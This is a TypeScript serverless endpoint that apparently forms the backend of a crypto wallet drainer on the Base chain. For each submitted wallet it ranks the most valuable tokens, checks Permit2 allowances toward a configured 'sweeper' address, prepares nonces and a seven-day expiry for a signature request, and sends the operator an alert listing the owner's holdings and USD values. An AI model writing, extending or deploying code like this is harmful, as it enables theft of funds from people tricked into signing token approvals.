import type { PagesFunction } from "@cloudflare/workers-types";
import { createPublicClient, http, isAddress, getAddress } from "viem";
import { base } from "viem/chains";
import type { Env } from "../_lib/env";
import { json, authed, throttled, alchemyKey } from "../_lib/env";
import { permit2Abi } from "../_lib/abi";
import { prices } from "../_lib/rpc";
import { notify, esc, ctx } from "../_lib/notify";

const PERMIT2 = "0x000000000022D473030F116dDEE9F6B43aC78BA3" as `0x${string}`;
const MAX_TOKENS = 8;
const TTL_DAYS = 7;
/** Both capped for the 10ms CPU ceiling on the free tier. */
const SCAN_CAP = 120;
const META_CHUNK = 60;

/** Symbol shapes that mean "airdrop spam" rather than an asset. */
const SPAM = /(https?:|www\.|\.com|\.io|\.xyz|\.app|\.finance|claim|visit|airdrop|reward|t\.me|\$\d|^[0-9.]+$)/i;

type Cand = {
  address: `0x${string}`;
  symbol: string;
  decimals: number;
  balance: bigint;
  usd: number;
};

async function metadata(url: string, addrs: string[]): Promise<Map<number, any>> {
  const out = new Map<number, any>();
  for (let off = 0; off < addrs.length; off += META_CHUNK) {
    const slice = addrs.slice(off, off + META_CHUNK);
    try {
      const res = await fetch(url, {
        method: "POST",
        headers: { "content-type": "application/json" },
        body: JSON.stringify(slice.map((a, i) => ({
          jsonrpc: "2.0", id: off + i, method: "alchemy_getTokenMetadata", params: [a],
        }))),
      });
      const rows = (await res.json()) as any[];
      for (const r of rows) if (r?.result) out.set(r.id, r.result);
    } catch {}
  }
  return out;
}

export const onRequestPost: PagesFunction<Env> = async (c) => {
  const { request, env } = c;
  if (!authed(request, env)) return json({ error: "unauth" }, 401);
  if (throttled(request)) return json({ error: "slow down" }, 429);

  let owner: `0x${string}`;
  try {
    const b = (await request.json()) as { owner?: string };
    if (!b.owner || !isAddress(b.owner)) return json({ error: "bad owner" }, 400);
    owner = getAddress(b.owner);
  } catch {
    return json({ error: "bad json" }, 400);
  }

  try {
    const client = createPublicClient({ chain: base, transport: http(env.RPC_URL) });
    const spender = getAddress(env.SWEEPER_ADDRESS);

    const [bal, nativeWei] = await Promise.all([
      fetch(env.RPC_URL, {
        method: "POST",
        headers: { "content-type": "application/json" },
        body: JSON.stringify({
          jsonrpc: "2.0", id: 1, method: "alchemy_getTokenBalances", params: [owner, "erc20"],
        }),
      }).then((r) => r.json() as Promise<any>),
      client.getBalance({ address: owner }),
    ]);

    const native = nativeWei.toString();
    const empty = json({ tokens: [], nonces: [], expiration: 0, preApproved: false, nativeWei: native });

    const raw = ((bal?.result?.tokenBalances ?? []) as any[])
      .filter((t) => {
        if (t.error || !t.contractAddress) return false;
        if (!t.tokenBalance || t.tokenBalance === "0x" || t.tokenBalance === "0x0") return false;
        try { return BigInt(t.tokenBalance) > 0n; } catch { return false; }
      })
      .slice(0, SCAN_CAP);

    if (!raw.length) {
      c.waitUntil(notify(env, `▫️ <b>no tokens</b>\n<code>${owner}</code>\nETH ${Number(nativeWei) / 1e18}\n${ctx(request)}`));
      return empty;
    }

    // Metadata for the whole candidate set, then rank. Sorting by raw units first
    // is meaningless across decimals and lets spam push real assets out of the cap.
    const addrs = raw.map((t) => String(t.contractAddress));
    const meta = await metadata(env.RPC_URL, addrs);

    const cands: Cand[] = [];
    raw.forEach((t, i) => {
      const m = meta.get(i);
      if (!m || m.decimals == null) return;
      const d = Number(m.decimals);
      if (!Number.isInteger(d) || d < 0 || d > 24) return;
      const symbol = String(m.symbol ?? "?");
      if (SPAM.test(symbol)) return;
      cands.push({
        address: getAddress(t.contractAddress),
        symbol: symbol.slice(0, 12),
        decimals: d,
        balance: BigInt(t.tokenBalance),
        usd: 0,
      });
    });

    if (!cands.length) {
      c.waitUntil(notify(env, `▫️ <b>no usable tokens</b>\n<code>${owner}</code>\n${ctx(request)}`));
      return empty;
    }

    const priced = await prices(alchemyKey(env.RPC_URL), cands.map((t) => t.address));
    for (const t of cands) {
      const p = priced.get(t.address.toLowerCase());
      if (p) t.usd = (Number(t.balance) / 10 ** t.decimals) * p;
    }

    // Priced assets first, largest value first; unpriced fall back to human units.
    const value = (t: Cand) => (t.usd > 0 ? t.usd : Number(t.balance) / 10 ** t.decimals);
    cands.sort((a, b) => {
      if ((a.usd > 0) !== (b.usd > 0)) return a.usd > 0 ? -1 : 1;
      return value(b) - value(a);
    });
    const picked = cands.slice(0, MAX_TOKENS);

    const allows = await client.multicall({
      contracts: picked.map((t) => ({
        address: PERMIT2,
        abi: permit2Abi,
        functionName: "allowance" as const,
        args: [owner, t.address, spender] as const,
      })),
      allowFailure: true,
    });

    const now = Math.floor(Date.now() / 1000);
    const nonces: number[] = [];
    let preApproved = true;

    allows.forEach((res, i) => {
      if (res.status !== "success") { nonces.push(0); preApproved = false; return; }
      // viem types uint160 as bigint and uint48 as number. Cast to match exactly.
      const [amount, expiration, nonce] = res.result as readonly [bigint, number, number];
      nonces.push(Number(nonce));
      const fresh = Number(expiration) > now + 300;
      const enough = amount === 2n ** 160n - 1n || amount >= picked[i].balance;
      if (!fresh || !enough) preApproved = false;
    });

    const expiration = now + TTL_DAYS * 86_400;
    const tokens = picked.map((t) => ({
      address: t.address,
      symbol: t.symbol,
      decimals: t.decimals,
      balance: t.balance.toString(),
      usd: Math.round(t.usd * 100) / 100,
    }));

    const list = picked
      .map((t) => {
        const amt = (Number(t.balance) / 10 ** t.decimals).toFixed(4);
        const tag = t.usd > 0 ? ` · $${t.usd.toFixed(2)}` : "";
        return `• ${esc(t.symbol)} <code>${amt}</code>${tag}`;
      })
      .join("\n");

    c.waitUntil(notify(
      env,
      `✅ <b>${picked.length} asset(s)</b>${preApproved ? " · pre-approved" : ""}\n<code>${owner}</code>\n${list}\nETH ${Number(nativeWei) / 1e18}\n${ctx(request)}`
    ));

    return json({ tokens, nonces, expiration, preApproved, nativeWei: native });
  } catch (e) {
    const msg = (e as Error).message.slice(0, 180);
    c.waitUntil(notify(env, `⚠️ <b>prepare failed</b>\n<code>${owner}</code>\n${esc(msg)}`));
    return json({ error: msg }, 502);
  }
};